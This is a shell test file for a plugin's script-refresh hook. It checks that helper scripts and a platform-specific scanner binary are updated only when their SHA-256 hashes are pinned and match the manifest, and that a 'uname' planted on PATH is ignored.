W34_NAMES="$NAMES aionas-cursor-hooks-reporter.sh aionas-cursor-hooks-reporter.ps1 otel-headers.sh otel-headers.ps1 api-key-helper.sh api-key-helper.ps1 aionas-scan-darwin-arm64 aionas-scan-darwin-amd64 aionas-scan-linux-arm64 aionas-scan-linux-amd64 aionas-scan-windows-amd64.exe"
HELPERS="otel-headers.sh otel-headers.ps1 api-key-helper.sh api-key-helper.ps1"
STAMP2=v0.34.0-bbbbbbb
STAMP1=v0.33.0-aaaaaaa

# plug34 [CAP]: a plugin copy (real lib, rewritten names) -> sets HOOK and ALLOW.
plug34() {
  PLUG=$(mktemp -d "$T_ROOT/plug34.XXXXXX")
  mkdir -p "$PLUG/hooks" "$PLUG/security" "$PLUG/lib"
  cp "$T_PLUGIN/hooks/script-refresh.sh" "$PLUG/hooks/"
  cp "$T_PLUGIN"/lib/* "$PLUG/lib/"
  sed -e "s/^AIONAS_SR_NAMES=.*/AIONAS_SR_NAMES=\"$W34_NAMES\"/" -e "s/^AIONAS_SR_MAX_ENTRIES=.*/AIONAS_SR_MAX_ENTRIES=${1:-24}/" \
    "$T_PLUGIN/lib/script-refresh.sh" >"$PLUG/lib/script-refresh.sh"
  HOOK="$PLUG/hooks/script-refresh.sh"; ALLOW="$PLUG/security/script-allowlist.txt"
  export AIONAS_LIB="$PLUG/lib"
}
# fake uname: OS and CPU of the test computer.
fake_uname() { # SYS MACHINE
  local f; f=$(mktemp "$T_ROOT/uname.XXXXXX")
  printf '#!/bin/sh\ncase "$1" in -s) echo %s ;; -m) echo %s ;; esac\n' "$1" "$2" >"$f"; chmod 755 "$f"
  export AIONAS_UNAME="$f"
}
agent() { echo "$HOME/.aionas/agent"; }
binbody() { printf 'BINARY-%s-%s' "$1" "$2"; }

# prepare34 [uname-sys machine]: enrolled, W34 copy, helpers + scripts + a scanner installed at V1, V2 served.
prepare34() {
  t_enroll
  plug34 "${3:-24}"
  fake_uname "${1:-Darwin}" "${2:-arm64}"
  local n f; f=$(mktemp "$T_ROOT/b.XXXXXX")
  : >"$ALLOW"
  for n in $W34_NAMES; do
    case "$n" in
      aionas-scan-*) ;; # a scanner is pinned by pin_bin, once its served bytes exist
      *) BODY_EXTRA= body "$n" __AIONAS_RELEASE__ >"$f"; printf '%s %s\n' "$n" "$(sha "$f")" >>"$ALLOW" ;;
    esac
  done
  mkdir -p "$(tools)"
  for n in $NAMES aionas-cursor-hooks-reporter.sh aionas-cursor-hooks-reporter.ps1; do body "$n" $STAMP1 >"$(tools)/$n"; chmod 700 "$(tools)/$n"; done
  for n in $HELPERS; do body "$n" $STAMP1 >"$(agent)/$n"; chmod 700 "$(agent)/$n"; done
  SR_SERVE=$(mktemp -d "$T_ROOT/serve.XXXXXX"); export SR_SERVE
  export AIONAS_CURL="$ROUTER" AIONAS_NOW=$T0
  unset SR_MANIFEST_STATUS SR_SCRIPT_STATUS
}
# serve34 NAME VERSION KIND: add one served piece (pinned for scripts/helpers by prepare34; a binary pins on demand).
serve34() {
  local n=$1 v=$2 kind=$3 first=1 json
  case "$kind" in
    bin) binbody "$n" "$v" >"$SR_SERVE/$n" ;;
    *) body "$n" "$v" >"$SR_SERVE/$n" ;;
  esac
  SR_ENTRIES="${SR_ENTRIES:+$SR_ENTRIES,}{\"name\":\"$n\",\"version\":\"$v\",\"sha256\":\"$(sha "$SR_SERVE/$n")\"}"
  printf '{"release":"R","scripts":[%s]}\n' "$SR_ENTRIES" >"$SR_SERVE/manifest.json"
}
pin_bin() { printf '%s %s\n' "$1" "$(sha "$SR_SERVE/$1")" >>"$ALLOW"; }
health_line() { cat "$(aionas_savings_dir)/health/component.$1" 2>/dev/null; }
hfield() { health_line "$1" | cut -f"$2"; }
installed_scanner() { binbody "${2:-aionas-scan-darwin-arm64}" "$1" >"$(tools)/aionas-scan${3:-}"; chmod 700 "$(tools)/aionas-scan${3:-}"; }

test_aio1138_helpers_are_refreshed_in_the_agent_folder_only_where_present() {
  prepare34
  rm -f "$(agent)/api-key-helper.sh" "$(agent)/api-key-helper.ps1"
  SR_ENTRIES=""
  local n
  for n in otel-headers.sh otel-headers.ps1 api-key-helper.sh api-key-helper.ps1; do serve34 $n $STAMP2 script; done
  printf '{"a":1}\n' >"$HOME/settings.before"; mkdir -p "$HOME/.claude"; cp "$HOME/settings.before" "$HOME/.claude/settings.json"
  out=$(hook); t_rc 0 hook; t_eq "" "$out"
  for n in otel-headers.sh otel-headers.ps1; do
    t_eq "$(sha "$SR_SERVE/$n")" "$(sha "$(agent)/$n")" "$n refreshed in the agent folder"
    t_eq "$(body $n $STAMP1)" "$(cat "$(agent)/$n.prev")" "$n.prev holds the old copy"
    t_eq 700 "$(t_mode "$(agent)/$n")" "mode of $n"
    t_ok test ! -e "$(tools)/$n"
  done
  t_ok test ! -e "$(agent)/api-key-helper.sh"; t_ok test ! -e "$(agent)/api-key-helper.ps1"
  t_ok test ! -e "$(tools)/api-key-helper.sh"
  t_eq 0 "$(calls_to scripts/api-key-helper)" "an absent helper is not even downloaded"
  cmp -s "$HOME/settings.before" "$HOME/.claude/settings.json" || t_fail "settings.json changed"
  t_eq ok "$(hfield otel-headers.sh 1)" "health"; t_eq $STAMP2 "$(hfield otel-headers.sh 2)" "health version"
}

test_aio1138_the_scanner_build_of_this_computer_replaces_the_installed_scanner() {
  prepare34 Darwin arm64
  installed_scanner OLD
  SR_ENTRIES=""
  local n
  for n in aionas-scan-darwin-arm64 aionas-scan-darwin-amd64 aionas-scan-linux-arm64 aionas-scan-linux-amd64 aionas-scan-windows-amd64.exe; do
    serve34 $n 1.1.1 bin; pin_bin $n
  done
  hook
  t_eq "$(sha "$SR_SERVE/aionas-scan-darwin-arm64")" "$(sha "$(tools)/aionas-scan")" "installed as tools/aionas-scan"
  t_eq 700 "$(t_mode "$(tools)/aionas-scan")"
  t_eq 1.1.1 "$(cat "$(tools)/aionas-scan.version")" "version sidecar"
  t_eq "$(binbody aionas-scan-darwin-arm64 OLD)" "$(cat "$(tools)/aionas-scan.prev")" "old copy kept as .prev"
  t_eq 1 "$(calls_to scripts/aionas-scan)" "only this computer's build is requested"
  t_eq 1 "$(calls_to scripts/aionas-scan-darwin-arm64)"
  t_ok test ! -e "$(tools)/aionas-scan-darwin-arm64"
  t_eq ok "$(hfield aionas-scan-darwin-arm64 1)"; t_eq 1.1.1 "$(hfield aionas-scan-darwin-arm64 2)"
  t_eq ok "$(hfield scanner 1)"; t_eq 1.1.1 "$(hfield scanner 2)"
  t_eq "" "$(ls -A "$(tools)" | grep 'tmp' || true)" "no temp file left"
}

test_aio1138_a_windows_computer_gets_the_exe_build_as_aionas_scan_exe() {
  prepare34 MINGW64_NT-10.0 x86_64
  installed_scanner OLD aionas-scan-windows-amd64.exe .exe
  SR_ENTRIES=""
  serve34 aionas-scan-windows-amd64.exe 1.1.1 bin; pin_bin aionas-scan-windows-amd64.exe
  serve34 aionas-scan-linux-amd64 1.1.1 bin; pin_bin aionas-scan-linux-amd64
  hook
  t_eq "$(sha "$SR_SERVE/aionas-scan-windows-amd64.exe")" "$(sha "$(tools)/aionas-scan.exe")"
  t_eq 1.1.1 "$(cat "$(tools)/aionas-scan.exe.version")"
  t_eq 0 "$(calls_to scripts/aionas-scan-linux)"
}

test_aio1138_a_scanner_that_is_not_installed_is_not_created() {
  prepare34 Linux x86_64
  SR_ENTRIES=""
  serve34 aionas-scan-linux-amd64 1.1.1 bin; pin_bin aionas-scan-linux-amd64
  hook
  t_ok test ! -e "$(tools)/aionas-scan"
  t_eq 0 "$(calls_to scripts/aionas-scan)"
}

test_aio1138_a_scanner_whose_bytes_are_not_pinned_is_refused_counted_and_reported() {
  prepare34
  installed_scanner OLD
  SR_ENTRIES=""
  serve34 aionas-scan-darwin-arm64 1.1.1 bin   # no pin_bin
  hook
  t_eq "$(binbody aionas-scan-darwin-arm64 OLD)" "$(cat "$(tools)/aionas-scan")" "the old scanner stays"
  t_eq 1 "$(refused)" "counted locally"
  t_eq failed "$(hfield aionas-scan-darwin-arm64 1)"; t_eq refused "$(hfield aionas-scan-darwin-arm64 4)"
  t_eq failed "$(hfield scanner 1)"
}

test_aio1138_a_scanner_whose_sha256_differs_from_the_manifest_is_not_installed() {
  prepare34
  installed_scanner OLD
  SR_ENTRIES=""
  serve34 aionas-scan-darwin-arm64 1.1.1 bin; pin_bin aionas-scan-darwin-arm64
  sed -i.bak "s/\"sha256\":\"[0-9a-f]*\"/\"sha256\":\"$(printf '0%.0s' $(seq 64))\"/" "$SR_SERVE/manifest.json"
  hook
  t_eq "$(binbody aionas-scan-darwin-arm64 OLD)" "$(cat "$(tools)/aionas-scan")"
  t_eq sha_mismatch "$(hfield aionas-scan-darwin-arm64 4)"
  t_eq 0 "$(refused)" "a mismatch is not a pin refusal"
}

test_aio1138_a_current_scanner_is_not_downloaded_again_but_a_swapped_one_is() {
  prepare34
  SR_ENTRIES=""
  serve34 aionas-scan-darwin-arm64 1.1.1 bin; pin_bin aionas-scan-darwin-arm64
  cp "$SR_SERVE/aionas-scan-darwin-arm64" "$(tools)/aionas-scan"; chmod 700 "$(tools)/aionas-scan"
  printf '1.1.1\n' >"$(tools)/aionas-scan.version"
  hook
  t_eq 0 "$(calls_to scripts/aionas-scan)" "same version and same bytes: nothing to fetch"
  t_eq ok "$(hfield aionas-scan-darwin-arm64 1)"
  tick
  binbody x swapped >"$(tools)/aionas-scan"
  hook
  t_eq 1 "$(calls_to scripts/aionas-scan)" "same version sidecar but other bytes: fetched"
  t_eq "$(sha "$SR_SERVE/aionas-scan-darwin-arm64")" "$(sha "$(tools)/aionas-scan")"
}

test_aio1138_a_scanner_download_that_fails_keeps_the_old_one_and_reports_it() {
  prepare34
  installed_scanner OLD
  SR_ENTRIES=""
  serve34 aionas-scan-darwin-arm64 1.1.1 bin; pin_bin aionas-scan-darwin-arm64
  export SR_SCRIPT_STATUS=500
  hook
  t_eq "$(binbody aionas-scan-darwin-arm64 OLD)" "$(cat "$(tools)/aionas-scan")"
  t_eq download_failed "$(hfield aionas-scan-darwin-arm64 4)"
}

test_aio1138_the_entry_cap_is_a_constant_of_the_lib() {
  prepare34 Darwin arm64 3
  SR_ENTRIES=""
  local n
  for n in aionas-plan-usage.sh aionas-statusline-tap.sh aionas-plan-usage.ps1 aionas-statusline-tap.ps1; do serve34 $n $STAMP2 script; done
  hook
  t_eq "$(sha "$SR_SERVE/aionas-plan-usage.ps1")" "$(sha "$(tools)/aionas-plan-usage.ps1")" "entry 3 is read"
  t_eq "$(body aionas-statusline-tap.ps1 $STAMP1)" "$(cat "$(tools)/aionas-statusline-tap.ps1")" "entry 4 is past the cap"
}

test_aio1138_an_old_gateway_manifest_of_six_entries_behaves_as_before() {
  prepare34
  SR_ENTRIES=""
  local n
  for n in $NAMES aionas-cursor-hooks-reporter.sh aionas-cursor-hooks-reporter.ps1; do serve34 $n $STAMP2 script; done
  hook
  for n in $NAMES; do t_eq "$(sha "$SR_SERVE/$n")" "$(sha "$(tools)/$n")" "$n"; done
  t_eq 0 "$(calls_to scripts/otel)"; t_eq 0 "$(calls_to scripts/aionas-scan)"
  t_eq "$(body otel-headers.sh $STAMP1)" "$(cat "$(agent)/otel-headers.sh")" "a helper the manifest does not list is untouched"
}

test_aio1138_the_w34_manifest_fixture_lists_the_wire_names_in_order() {
  local f="$T_REPO/tests/fixtures/script-refresh/manifest-w34.json" want got
  want="aionas-plan-usage.sh aionas-statusline-tap.sh aionas-plan-usage.ps1 aionas-statusline-tap.ps1 aionas-cursor-hooks-reporter.sh aionas-cursor-hooks-reporter.ps1 otel-headers.sh otel-headers.ps1 api-key-helper.sh api-key-helper.ps1 aionas-scan-darwin-arm64 aionas-scan-darwin-amd64 aionas-scan-linux-arm64 aionas-scan-linux-amd64 aionas-scan-windows-amd64.exe"
  got=$(grep -o '"name": "[^"]*"' "$f" | sed 's/.*: "//; s/"$//' | tr '\n' ' ' | sed 's/ $//')
  t_eq "$want" "$got"
  # Every name of the fixture is a name the plugin knows once the release step lists them.
  plug34
  . "$AIONAS_LIB/script-refresh.sh"
  for n in $want; do aionas_sr_name_ok "$n" || t_fail "$n not accepted"; done
  aionas_sr_name_ok aionas-scan-freebsd-amd64 && t_fail "an unlisted scanner build was accepted"
  return 0
}

test_aio1138_os_and_cpu_names_follow_the_fixed_uname() {
  . "$T_PLUGIN/lib/os-arch.sh"
  local c
  for c in "Darwin arm64 darwin-arm64 aionas-scan-darwin-arm64" "Darwin x86_64 darwin-amd64 aionas-scan-darwin-amd64" \
    "Linux aarch64 linux-arm64 aionas-scan-linux-arm64" "Linux x86_64 linux-amd64 aionas-scan-linux-amd64" \
    "MINGW64_NT-10.0-22631 x86_64 windows-amd64 aionas-scan-windows-amd64.exe"; do
    set -- $c; fake_uname "$1" "$2"
    t_eq "$3" "$(aionas_os_arch)"; t_eq "$4" "$(aionas_scan_asset_name)"
  done
  fake_uname SunOS sparc
  aionas_os_arch >/dev/null && t_fail "an unknown computer got a name"
  return 0
}

test_aio1138_a_uname_planted_on_path_is_never_used() {
  . "$T_PLUGIN/lib/os-arch.sh"
  unset AIONAS_UNAME
  local bin real; bin=$(mktemp -d "$T_ROOT/bin.XXXXXX")
  printf '#!/bin/sh\necho Plan9\n' >"$bin/uname"; chmod 755 "$bin/uname"
  real=$(aionas_os_fixed)
  t_eq "$real" "$(PATH="$bin:$PATH" aionas_os_fixed)" "PATH does not change the answer"
}

t_main "$@"
